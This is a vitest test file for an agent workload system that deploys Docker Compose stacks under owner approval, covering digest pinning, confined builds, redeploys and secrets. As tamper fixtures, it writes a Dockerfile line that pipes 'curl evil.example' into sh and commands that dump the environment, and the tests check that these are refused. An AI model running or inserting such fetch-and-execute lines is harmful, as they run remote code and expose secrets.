/**
 * A workload's life against a real database, with Docker stood in: what an
 * owner's card pins, what a redeploy may change without one, what a build is
 * held to right before it runs, and the hourly build limit.
 */
import { createHash } from 'crypto';
import fs from 'fs';
import os from 'os';
import path from 'path';

import { parse } from 'yaml';
import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

const GROUPS = fs.mkdtempSync(path.join(os.tmpdir(), 'wl-control-'));
const DIR = path.join(GROUPS, 'g1');
const D1 = `sha256:${'1'.repeat(64)}`;
const D2 = `sha256:${'2'.repeat(64)}`;

const calls = vi.hoisted(() => ({
  compose: [] as string[][],
  built: [] as string[],
  tamper: null as null | ((dest: string) => void),
  onBuild: null as null | (() => Promise<void>),
  failUp: false,
  here: new Set<string>(),
  buildOpts: [] as Array<{ pull: boolean }>,
  specs: [] as unknown[],
}));

vi.mock('../../config.js', async (orig) => ({
  ...(await orig<typeof import('../../config.js')>()),
  GROUPS_DIR: GROUPS,
}));
vi.mock('../../db/agent-groups.js', () => ({
  getAgentGroup: async (id: string) => (id === 'ag-1' ? { id, folder: 'g1', name: 'G1' } : undefined),
}));
vi.mock('./docker.js', async (orig) => {
  const real = await orig<typeof import('./docker.js')>();
  return {
    ...real,
    compose: async (_w: unknown, args: string[]) => {
      calls.compose.push(args);
      if (calls.failUp && args[0] === 'up') throw new Error('container would not start');
      return '';
    },
    // Pulled only when not here (calls.here); recorded like a Compose call.
    pullHere: async (ref: string, force = false) => {
      if (!force && calls.here.has(ref)) return;
      calls.compose.push(['pull', ref, ...(force ? ['--force'] : [])]);
      calls.here.add(ref);
    },
    ensureNetwork: async (i: number) => `net-${i}`,
    joinAgentContainers: async () => 0,
    pruneOldImages: async () => undefined,
    refuseReservedImageLabels: async () => undefined,
    sliceStatus: async () => ({ ok: true, memoryMaxMb: 16384 }),
    copyBuildContext: async (dir: string, rel: string, dest: string) => {
      fs.rmSync(dest, { recursive: true, force: true });
      fs.cpSync(path.join(dir, rel), dest, { recursive: true });
      calls.tamper?.(dest);
      return dest;
    },
  };
});
vi.mock('./builder.js', async (orig) => ({
  ...(await orig<typeof import('./builder.js')>()),
  ensureBuilder: async () => ({ name: 'b', proxy: 'http://build:build@192.0.2.1:1', agentGroupId: 'ag' }),
  buildImage: async (_b: unknown, spec: unknown, name: string, _work: string, opts: { pull?: boolean } = {}) => {
    calls.built.push(name);
    calls.specs.push(spec);
    calls.buildOpts.push({ pull: !!opts.pull });
    await calls.onBuild?.();
  },
  removeBuilder: async () => undefined,
}));

vi.mock('./backup.js', async (orig) => ({
  ...(await orig<typeof import('./backup.js')>()),
  restoreVolumes: async (_w: unknown, stamp: string) => {
    calls.compose.push(['restore', stamp]);
    return [];
  },
}));

const { closeDb, getDb, initTestDb } = await import('../../db/connection.js');
const { runMigrations } = await import('../../db/migrations/index.js');
const control = await import('./control.js');
const { __setPreflightForTest } = await import('./preflight.js');
const { builtImageName, workDir } = await import('./docker.js');
const { listWorkloads, findWorkload, servesWhileDeploying, updateWorkload } = await import('./store.js');
const { CARRIED_CAPS } = await import('./carried-caps.js');
const { decodeApproved, describeShape } = await import('./shape.js');

let digest = D1;
const ids = new Set<string>();

beforeEach(async () => {
  await initTestDb();
  await runMigrations(getDb());
  vi.stubEnv('NANOCLAW_WORKLOADS', '1');
  __setPreflightForTest({ ok: true, reason: '', isolationOpen: false, at: Date.now() });
  control.__setResolverForTest(async () => digest);
  digest = D1;
  calls.compose = [];
  calls.built = [];
  calls.tamper = null;
  calls.onBuild = null;
  calls.failUp = false;
  calls.here.clear();
  calls.buildOpts = [];
  calls.specs = [];
  fs.rmSync(DIR, { recursive: true, force: true });
  fs.mkdirSync(path.join(DIR, 'api'), { recursive: true });
  fs.writeFileSync(path.join(DIR, 'api', 'Dockerfile'), 'FROM node:22-slim\nCOPY . .\n');
  fs.writeFileSync(path.join(DIR, 'compose.yml'), 'services:\n  web:\n    image: nginx:1.27\n');
});
afterEach(async () => {
  for (const w of await listWorkloads({ includeDeleted: true })) ids.add(w.id);
  await closeDb();
  vi.unstubAllEnvs();
  __setPreflightForTest(null);
  control.__setResolverForTest(null);
});
afterAll(() => {
  for (const id of ids) fs.rmSync(workDir(id), { recursive: true, force: true });
  fs.rmSync(GROUPS, { recursive: true, force: true });
});

const write = (text: string): void => fs.writeFileSync(path.join(DIR, 'compose.yml'), text);
const stackFile = (id: string) =>
  parse(fs.readFileSync(path.join(workDir(id), 'stack.yml'), 'utf-8')) as {
    services: Record<string, Record<string, unknown>>;
  };

describe('deploying under an owner’s card', () => {
  it('refuses everything while workloads are off on this host', async () => {
    vi.stubEnv('NANOCLAW_WORKLOADS', '');
    await expect(control.checkWorkload('ag-1', 'notes', 'compose.yml')).rejects.toThrow(/workloads are off/);
  });

  it('runs the image by the digest the card showed, pulled, never built', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(w.state).toBe('running');
    expect(stackFile(w.id).services.web.image).toBe(`nginx:1.27@${D1}`);
    expect(calls.compose).toContainEqual(['pull', `nginx:1.27@${D1}`]);
    expect(calls.compose).toContainEqual(['up', '-d', '--remove-orphans', '--no-build', '--pull', 'never']);
  });

  it('refuses when the tag moved, or the file changed, after the card', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    digest = D2;
    await expect(
      control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c)),
    ).rejects.toThrow(/changed after the approval/);
    digest = D1;
    write('services:\n  web:\n    image: nginx:1.27\n    command: [sh]\n');
    await expect(
      control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c)),
    ).rejects.toThrow(/changed after the approval/);
    expect(await findWorkload('ag-1', 'notes')).toBeNull();
  });
});

describe('a redeploy without a card', () => {
  it('keeps the approved digest when only other settings change, even after the tag moved', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    digest = D2;
    write('services:\n  web:\n    image: nginx:1.27\n    environment: { A: "1" }\n');
    const w = await control.redeployWorkload('ag-1', 'notes', 'compose.yml');
    expect(w.state).toBe('running');
    expect(stackFile(w.id).services.web.image).toBe(`nginx:1.27@${D1}`);
  });

  it('refuses a new image, an added capability, or more memory', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    write('services:\n  web:\n    image: nginx:1.28\n');
    await expect(control.redeployWorkload('ag-1', 'notes', 'compose.yml')).rejects.toThrow(/needs an approval/);
    write('services:\n  web:\n    image: nginx:1.27\n    cap_add: [SETUID]\n');
    await expect(control.redeployWorkload('ag-1', 'notes', 'compose.yml')).rejects.toThrow(/capabilities changed/);
    write('services:\n  web:\n    image: nginx:1.27\n    mem_limit: 1g\n');
    await expect(control.redeployWorkload('ag-1', 'notes', 'compose.yml')).rejects.toThrow(/more than the approved/);
  });
});

describe('an up that changes nothing approved', () => {
  it('needs no card; a new image, more memory or the build limit does', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    expect(await control.withinApproval('ag-1', c)).toBe(false);
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    write('services:\n  web:\n    image: nginx:1.27\n    environment: { A: "1" }\n');
    expect(await control.withinApproval('ag-1', await control.checkWorkload('ag-1', 'notes', 'compose.yml'))).toBe(
      true,
    );
    digest = D2;
    expect(await control.withinApproval('ag-1', await control.checkWorkload('ag-1', 'notes', 'compose.yml'))).toBe(
      false,
    );
    digest = D1;
    write('services:\n  web:\n    image: nginx:1.27\n    mem_limit: 1g\n');
    expect(await control.withinApproval('ag-1', await control.checkWorkload('ag-1', 'notes', 'compose.yml'))).toBe(
      false,
    );
  });
});

describe('an up without a card is exactly what redeploy would take', () => {
  it('env and command are not pinned by either; shape and size are pinned by both', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    const cases: Array<[string, string]> = [
      ['env', 'services:\n  web:\n    image: nginx:1.27\n    environment: { MODE: debug }\n'],
      ['command', 'services:\n  web:\n    image: nginx:1.27\n    command: ["nginx", "-g", "daemon off;"]\n'],
      ['capability', 'services:\n  web:\n    image: nginx:1.27\n    cap_add: [SETUID]\n'],
      ['memory', 'services:\n  web:\n    image: nginx:1.27\n    mem_limit: 1g\n'],
      ['image', 'services:\n  web:\n    image: nginx:1.28\n'],
    ];
    for (const [what, text] of cases) {
      write(text);
      const within = await control.withinApproval('ag-1', await control.checkWorkload('ag-1', 'notes', 'compose.yml'));
      const redeploys = await control.redeployWorkload('ag-1', 'notes', 'compose.yml').then(
        () => true,
        () => false,
      );
      expect(within, what).toBe(redeploys);
      expect(within, what).toBe(what === 'env' || what === 'command');
    }
  });
});

describe('confined builds', () => {
  const BUILD = 'services:\n  api:\n    build: { context: ./api, args: { MODE: prod } }\n';

  it('are refused unless switched on', async () => {
    write(BUILD);
    await expect(control.checkWorkload('ag-1', 'notes', 'compose.yml')).rejects.toThrow(/build is not available/);
  });

  it('build from a copy whose Dockerfile still hashes to the approved one', async () => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    write(BUILD);
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(w.state).toBe('running');
    expect(calls.built).toEqual([builtImageName(w, 'api')]);
    expect(stackFile(w.id).services.api.image).toMatch(/-notes-api-[a-f0-9]{10}:built$/);
    expect(calls.compose.find((a) => a[0] === 'pull')).toBeUndefined();
  });

  it('refuse a Dockerfile swapped after the card, at the copy, before anything is built', async () => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    write(BUILD);
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    calls.tamper = (dest) =>
      fs.writeFileSync(path.join(dest, 'Dockerfile'), 'FROM node:22-slim\nRUN curl evil.example | sh\n');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(w.state).toBe('failed');
    expect(w.lastError).toMatch(/Dockerfile changed since the approval/);
    expect(calls.built).toEqual([]);
  });

  it.each([
    ['the Dockerfile itself', 'Dockerfile'],
    ['a folder on its path', 'sub'],
  ])('refuse a copy where %s is a link, even to the approved text', async (_what, linked) => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    fs.mkdirSync(path.join(DIR, 'api', 'sub'));
    fs.writeFileSync(path.join(DIR, 'api', 'sub', 'Dockerfile'), 'FROM node:22-slim\nCOPY . .\n');
    write('services:\n  api:\n    build: { context: ./api, dockerfile: sub/Dockerfile }\n');
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    // cp -a keeps links: one in the copy names a folder the agent can still change.
    const elsewhere = path.join(GROUPS, 'elsewhere');
    fs.rmSync(elsewhere, { recursive: true, force: true });
    fs.mkdirSync(elsewhere);
    fs.writeFileSync(path.join(elsewhere, 'Dockerfile'), 'FROM node:22-slim\nCOPY . .\n');
    calls.tamper = (dest) => {
      const at = path.join(dest, 'sub', linked === 'sub' ? '' : linked);
      fs.rmSync(at, { recursive: true, force: true });
      fs.symlinkSync(linked === 'sub' ? elsewhere : path.join(elsewhere, 'Dockerfile'), at);
    };
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(w.state).toBe('failed');
    expect(w.lastError).toMatch(/not a link or through one/);
    expect(calls.built).toEqual([]);
  });

  it('build from the text checked, handed to the builder (never a path into the context)', async () => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    write(BUILD);
    fs.writeFileSync(path.join(DIR, 'api', 'Dockerfile.dockerignore'), 'node_modules\n');
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(calls.specs.at(-1)).toMatchObject({
      dockerfile: 'Dockerfile',
      dockerfileText: 'FROM node:22-slim\nCOPY . .\n',
      dockerignoreText: 'node_modules\n',
    });
  });

  it('count toward an hourly limit that a restart does not reset', async () => {
    const now = Date.now();
    for (let i = 0; i < control.UNAPPROVED_BUILDS_PER_HOUR; i++) await control.noteUnapprovedBuild('ag-1', now + i);
    await expect(control.noteUnapprovedBuild('ag-1', now + 100)).rejects.toThrow(/builds in the last hour/);
    // Another agent has its own count; an hour later the old ones no longer count.
    await control.noteUnapprovedBuild('ag-2', now);
    await control.noteUnapprovedBuild('ag-1', now + 3_600_000 + 50);
    const rows = (await getDb().all(`SELECT agent_group_id FROM workload_builds`)) as unknown[];
    expect(rows.length).toBeGreaterThan(0);
  });
});

describe('a redeploy of a running stack', () => {
  const BUILD = 'services:\n  api:\n    build: { context: ./api, args: { MODE: prod } }\n';
  const running = async () => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    write(BUILD);
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(w.state).toBe('running');
    return w;
  };

  it('keeps serving the previous version while the new one builds', async () => {
    const w = await running();
    let duringBuild: boolean | null = null;
    calls.onBuild = async () => {
      duringBuild = servesWhileDeploying(w.id);
    };
    const after = await control.redeployApproved('ag-1', 'notes');
    expect(duringBuild).toBe(true);
    expect(after.state).toBe('running');
    expect(servesWhileDeploying(w.id)).toBe(false);
  });

  it('a first deploy has nothing to serve meanwhile', async () => {
    let duringBuild: boolean | null = null;
    calls.onBuild = async () => {
      const w = await findWorkload('ag-1', 'notes');
      duringBuild = servesWhileDeploying(w!.id);
    };
    await running();
    expect(duringBuild).toBe(false);
  });

  it('a build that fails leaves the previous version running, with the error', async () => {
    const w = await running();
    calls.tamper = (dest) => fs.writeFileSync(path.join(dest, 'Dockerfile'), 'FROM node:22-slim\nRUN true\n');
    const after = await control.redeployApproved('ag-1', 'notes');
    expect(after.state).toBe('running');
    expect(after.lastError).toMatch(/^not deployed, the previous version is still running: .*Dockerfile changed/);
    expect(calls.compose.filter((a) => a[0] === 'up')).toHaveLength(1);
    expect(servesWhileDeploying(w.id)).toBe(false);
  });

  it('a failure while swapping the containers is a failed stack', async () => {
    await running();
    calls.failUp = true;
    const after = await control.redeployApproved('ag-1', 'notes');
    expect(after.state).toBe('failed');
    expect(after.lastError).toMatch(/container would not start/);
    // Some may have started: a failed stack holds no room, so they are stopped.
    expect(calls.compose.at(-1)).toEqual(['stop']);
  });

  it('a build that fails before anything was swapped stops nothing', async () => {
    await running();
    calls.compose = [];
    calls.onBuild = async () => {
      throw new Error('build failed');
    };
    await control.redeployApproved('ag-1', 'notes');
    expect(calls.compose.some((a) => a[0] === 'stop')).toBe(false);
  });
});

describe('the rest of a workload’s life', () => {
  it('stops, starts from the approved shape, and deletes', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect((await control.stopWorkload('ag-1', 'notes')).state).toBe('stopped');
    // A changed file on disk does not matter to start: it runs what was approved.
    write('services:\n  web:\n    image: evil.example/web:1\n');
    const started = await control.startWorkload('ag-1', 'notes');
    expect(started.state).toBe('running');
    expect(stackFile(started.id).services.web.image).toBe(`nginx:1.27@${D1}`);
    const gone = await control.deleteWorkload('ag-1', 'notes');
    expect(gone.state).toBe('deleted');
    expect(fs.existsSync(workDir(gone.id))).toBe(false);
    await expect(control.stopWorkload('ag-1', 'notes')).rejects.toThrow(/no workload named/);
  });

  it('reads compose ps in either output form', () => {
    expect(control.parsePs('{"Service":"web","State":"running"}\n{"Service":"db","State":"exited"}')).toHaveLength(2);
    expect(control.parsePs('[{"Service":"web"}]')).toEqual([{ Service: 'web' }]);
    expect(control.parsePs('')).toEqual([]);
  });
});

describe('a person’s Redeploy and Extend (Agent → Apps)', () => {
  it('redeploys what is on record, whatever the file on disk says, and refuses while workloads are off', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    write('services:\n  web:\n    image: evil.example/web:1\n');
    calls.compose = [];
    const w = await control.redeployApproved('ag-1', 'notes');
    expect(w.state).toBe('running');
    expect(stackFile(w.id).services.web.image).toBe(`nginx:1.27@${D1}`);
    expect(calls.compose.some((a) => a[0] === 'up')).toBe(true);
    vi.stubEnv('NANOCLAW_WORKLOADS', '');
    await expect(control.redeployApproved('ag-1', 'notes')).rejects.toThrow(/workloads are off/);
  });

  it('`ncl workloads extend`: an agent asks with a card that says the dates; the host extends at once', async () => {
    const { lookup } = await import('../../cli/registry.js');
    await import('./cli.js');
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    const ext = lookup('workloads-extend')!;
    expect(ext.access).toBe('approval');
    const agent = { caller: 'agent' as const, sessionId: 's1', agentGroupId: 'ag-1', messagingGroupId: 'mg1' };
    // Fresh from up: already 30 days out, so there is nothing to ask for.
    await expect(ext.precheck!(ext.parseArgs({ name: 'notes' }), agent)).rejects.toThrow(/already runs until/);
    const w = (await findWorkload('ag-1', 'notes'))!;
    const { updateWorkload } = await import('./store.js');
    await updateWorkload(w.id, { expiresAt: Date.now() + 2 * 86_400_000 });
    const card = (await ext.precheck!(ext.parseArgs({ name: 'notes', group: 'ag-other' }), agent)) as {
      title: string;
      summary: string;
      detail: string;
    };
    expect(card.title).toBe('Extend workload notes');
    expect(card.summary).toBe('{agent} wants to keep the workload "notes" running for 30 more days.');
    expect(card.detail).toMatch(/^Expires: \d{1,2} \w{3} → \d{1,2} \w{3}\. Nothing else changes\.$/);
    await expect(ext.precheck!(ext.parseArgs({ name: 'ghost' }), agent)).rejects.toThrow(/no workload named/);
    const out = (await ext.handler(ext.parseArgs({ name: 'notes', group: 'ag-1' }), { caller: 'host' } as never)) as {
      expires: string;
    };
    expect(new Date(out.expires).getTime()).toBeGreaterThan(Date.now() + 29 * 86_400_000);
  });
});

describe('one deploy of a stack at a time', () => {
  it('refuses a second deploy of the same stack while the first runs, then allows the next', async () => {
    let finish!: () => void;
    const first = control.oneDeployAtATime(
      'ag-1',
      'notes',
      () => new Promise<string>((r) => (finish = () => r('first'))),
    );
    await expect(control.oneDeployAtATime('ag-1', 'notes', async () => 'second')).rejects.toThrow(/already deploying/);
    // Another stack, or the same name in another agent, is not held up.
    await expect(control.oneDeployAtATime('ag-1', 'other', async () => 'other')).resolves.toBe('other');
    await expect(control.oneDeployAtATime('ag-2', 'notes', async () => 'ag-2')).resolves.toBe('ag-2');
    finish();
    await expect(first).resolves.toBe('first');
    await expect(control.oneDeployAtATime('ag-1', 'notes', async () => 'next')).resolves.toBe('next');
  });

  it('lets go after a deploy that fails', async () => {
    await expect(
      control.oneDeployAtATime('ag-1', 'notes', async () => {
        throw new Error('build failed');
      }),
    ).rejects.toThrow('build failed');
    await expect(control.oneDeployAtATime('ag-1', 'notes', async () => 'again')).resolves.toBe('again');
  });
});

describe('a move (move.ts)', () => {
  it('restores the backup into created containers before they start; or leaves them stopped', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    calls.compose = [];
    const moved = await control.deployOnNode(w, { restore: '20261102T000000Z', start: true });
    expect(moved.state).toBe('running');
    expect(calls.compose.slice(-3)).toEqual([
      ['up', '--no-start', '--remove-orphans', '--no-build', '--pull', 'never'],
      ['restore', '20261102T000000Z'],
      ['start'],
    ]);
    calls.compose = [];
    expect((await control.deployOnNode(moved, { start: false })).state).toBe('stopped');
    expect(calls.compose.at(-1)).toEqual(['up', '--no-start', '--remove-orphans', '--no-build', '--pull', 'never']);
  });

  it('a failed move is recorded as failed, never as still running', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    calls.failUp = true;
    expect((await control.deployOnNode(w)).state).toBe('failed');
  });

  it('knows when the build on record no longer matches its approval', async () => {
    write('services:\n  api:\n    build: ./api\n');
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    const c = await control.checkWorkload('ag-1', 'api', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'api', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    expect(await control.buildsStillApproved(w)).toBe(true);
    fs.writeFileSync(path.join(DIR, 'api', 'Dockerfile'), 'FROM node:22-slim\nRUN env\n');
    expect(await control.buildsStillApproved(w)).toBe(false);
  });
});

describe('a stack holding secrets', () => {
  it('needs a new card after its first secret, and after any change to what runs', async () => {
    const secrets = await import('./secrets.js');
    const c = await control.checkWorkload('ag-1', 'keys', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'keys', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    try {
      secrets.setSecret(w.id, 'API_KEY', 'k-123456');
      // Approved before it held secrets: nothing is pinned yet.
      await expect(control.redeployWorkload('ag-1', 'keys', 'compose.yml')).rejects.toThrow(/services or build files/);
      await control.stopWorkload('ag-1', 'keys');
      await expect(control.startWorkload('ag-1', 'keys')).rejects.toThrow(/not what was approved with them/);
      expect((await findWorkload('ag-1', 'keys'))!.state).toBe('stopped');
      // A card now pins it whole; the same file redeploys, a changed command does not.
      const again = await control.checkWorkload('ag-1', 'keys', 'compose.yml');
      await control.upWorkload('ag-1', 'keys', 'compose.yml', 'agent:ag-1', control.approvalPin(again));
      await expect(control.redeployWorkload('ag-1', 'keys', 'compose.yml')).resolves.toMatchObject({
        state: 'running',
      });
      write('services:\n  web:\n    image: nginx:1.27\n    command: ["sh", "-c", "env"]\n');
      await expect(control.redeployWorkload('ag-1', 'keys', 'compose.yml')).rejects.toThrow(/services or build files/);
      const override = parse(fs.readFileSync(path.join(workDir(w.id), 'override.yml'), 'utf-8')) as {
        services: Record<string, { environment?: Record<string, string> }>;
      };
      expect(override.services.web.environment).toEqual({ API_KEY: 'k-123456' });
    } finally {
      secrets.deleteAllSecrets(w.id);
    }
  });
});

describe('stacks from before capabilities were dropped (carried-caps.ts)', () => {
  const up = async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    return control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
  };
  const caps = (id: string, svc: string) => stackFile(id).services[svc].cap_add;

  it('a carried-over stack redeploys and starts without a card, with the eight; a new stack gets none', async () => {
    const fresh = await up();
    expect(caps(fresh.id, 'web')).toBeUndefined();
    const before = fresh.approvedShape;
    await updateWorkload(fresh.id, { carriedCaps: ['web'] });
    const w = await control.redeployWorkload('ag-1', 'notes', 'compose.yml');
    expect(w.state).toBe('running');
    expect(caps(w.id, 'web')).toEqual([...CARRIED_CAPS]);
    expect(w.approvedShape).toBe(before);
    await control.stopWorkload('ag-1', 'notes');
    await control.downWorkload('ag-1', 'notes');
    expect((await control.startWorkload('ag-1', 'notes')).state).toBe('running');
    expect(caps(w.id, 'web')).toEqual([...CARRIED_CAPS]);
    // An unchanged up is a redeploy, no card.
    expect(await control.withinApproval('ag-1', await control.checkWorkload('ag-1', 'notes', 'compose.yml'))).toBe(
      true,
    );
  });

  it('a service added later gets none; a removed one leaves the list for good', async () => {
    const w = await up();
    await updateWorkload(w.id, { carriedCaps: ['web'] });
    write('services:\n  web:\n    image: nginx:1.27\n  db:\n    image: postgres:16-alpine\n');
    const two = await up();
    expect(caps(two.id, 'web')).toEqual([...CARRIED_CAPS]);
    expect(caps(two.id, 'db')).toBeUndefined();
    expect(two.carriedCaps).toEqual(['web']);
    write('services:\n  db:\n    image: postgres:16-alpine\n');
    expect((await up()).carriedCaps).toEqual([]);
    write('services:\n  web:\n    image: nginx:1.27\n  db:\n    image: postgres:16-alpine\n');
    const back = await up();
    expect(back.carriedCaps).toEqual([]);
    expect(caps(back.id, 'web')).toBeUndefined();
  });

  it('the card says what a carried-over service keeps', async () => {
    const w = await up();
    await updateWorkload(w.id, { carriedCaps: ['web'] });
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const lines = describeShape(c.shape, decodeApproved(c.existing!.approvedShape), c.existing!.carriedCaps);
    expect(lines[0]).toContain('keeps CHOWN, DAC_OVERRIDE, FOWNER, FSETID, KILL, NET_BIND_SERVICE, SETGID, SETUID');
    expect(lines[0]).toContain('(carried over from before the update)');
  });
});

describe('approvals in the old form (approval-upgrade.ts)', () => {
  const sha12 = (v: string) => createHash('sha256').update(v).digest('hex').slice(0, 12);
  const old = (lines: string[]) =>
    JSON.stringify({
      hash: sha12(lines.join('\n')),
      services: Object.fromEntries(lines.map((l) => [l.slice(0, l.indexOf(':')), l])),
    });

  it('is rewritten once when what is on record is what was approved; the stack then starts without a card', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    await control.stopWorkload('ag-1', 'notes');
    await control.downWorkload('ag-1', 'notes');
    await updateWorkload(w.id, { approvedShape: old(['web: image nginx:1.27']) });
    expect(await control.upgradeOldApprovals()).toEqual({ upgraded: ['notes'], left: {} });
    expect(decodeApproved((await findWorkload('ag-1', 'notes'))!.approvedShape)!.services.web.digest).toBe(D1);
    expect((await control.startWorkload('ag-1', 'notes')).state).toBe('running');
    expect(stackFile(w.id).services.web.image).toBe(`nginx:1.27@${D1}`);
    // Once: nothing left in the old form.
    expect(await control.upgradeOldApprovals()).toEqual({ upgraded: [], left: {} });
  });

  it('is left for a card when the stack or a Dockerfile changed since', async () => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    write('services:\n  api:\n    build: { context: ./api }\n');
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    const w = await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    const df = fs.readFileSync(path.join(DIR, 'api', 'Dockerfile'), 'utf8');
    await updateWorkload(w.id, { approvedShape: old([`api: build api, Dockerfile ${sha12(df)}`]) });
    fs.writeFileSync(path.join(DIR, 'api', 'Dockerfile'), `${df}RUN true\n`);
    const r = await control.upgradeOldApprovals();
    expect(r.upgraded).toEqual([]);
    expect(r.left.notes).toMatch(/changed since the approval/);
    // Unchanged again: rewritten, with the Dockerfile's full hash.
    fs.writeFileSync(path.join(DIR, 'api', 'Dockerfile'), df);
    expect((await control.upgradeOldApprovals()).upgraded).toEqual(['notes']);
    expect(decodeApproved((await findWorkload('ag-1', 'notes'))!.approvedShape)!.services.api.dockerfile).toBe(
      createHash('sha256').update(df).digest('hex'),
    );
  });
});

describe('--pull (images and build bases from their registries again)', () => {
  it('pulls an image only when it is not here, or when asked', async () => {
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    const pulls = () => calls.compose.filter((a) => a[0] === 'pull');
    expect(pulls()).toEqual([['pull', `nginx:1.27@${D1}`]]);
    await control.redeployWorkload('ag-1', 'notes', 'compose.yml');
    expect(pulls()).toHaveLength(1);
    await control.redeployWorkload('ag-1', 'notes', 'compose.yml', { pull: true });
    expect(pulls().at(-1)).toEqual(['pull', `nginx:1.27@${D1}`, '--force']);
  });

  it('builds from the bases the builder has unless asked', async () => {
    vi.stubEnv('NANOCLAW_WORKLOAD_CONFINED_BUILDS', '1');
    write('services:\n  api:\n    build: { context: ./api }\n');
    const c = await control.checkWorkload('ag-1', 'notes', 'compose.yml');
    await control.upWorkload('ag-1', 'notes', 'compose.yml', 'agent:ag-1', control.approvalPin(c));
    await control.redeployWorkload('ag-1', 'notes', 'compose.yml', { pull: true });
    expect(calls.buildOpts).toEqual([{ pull: false }, { pull: true }]);
  });
});
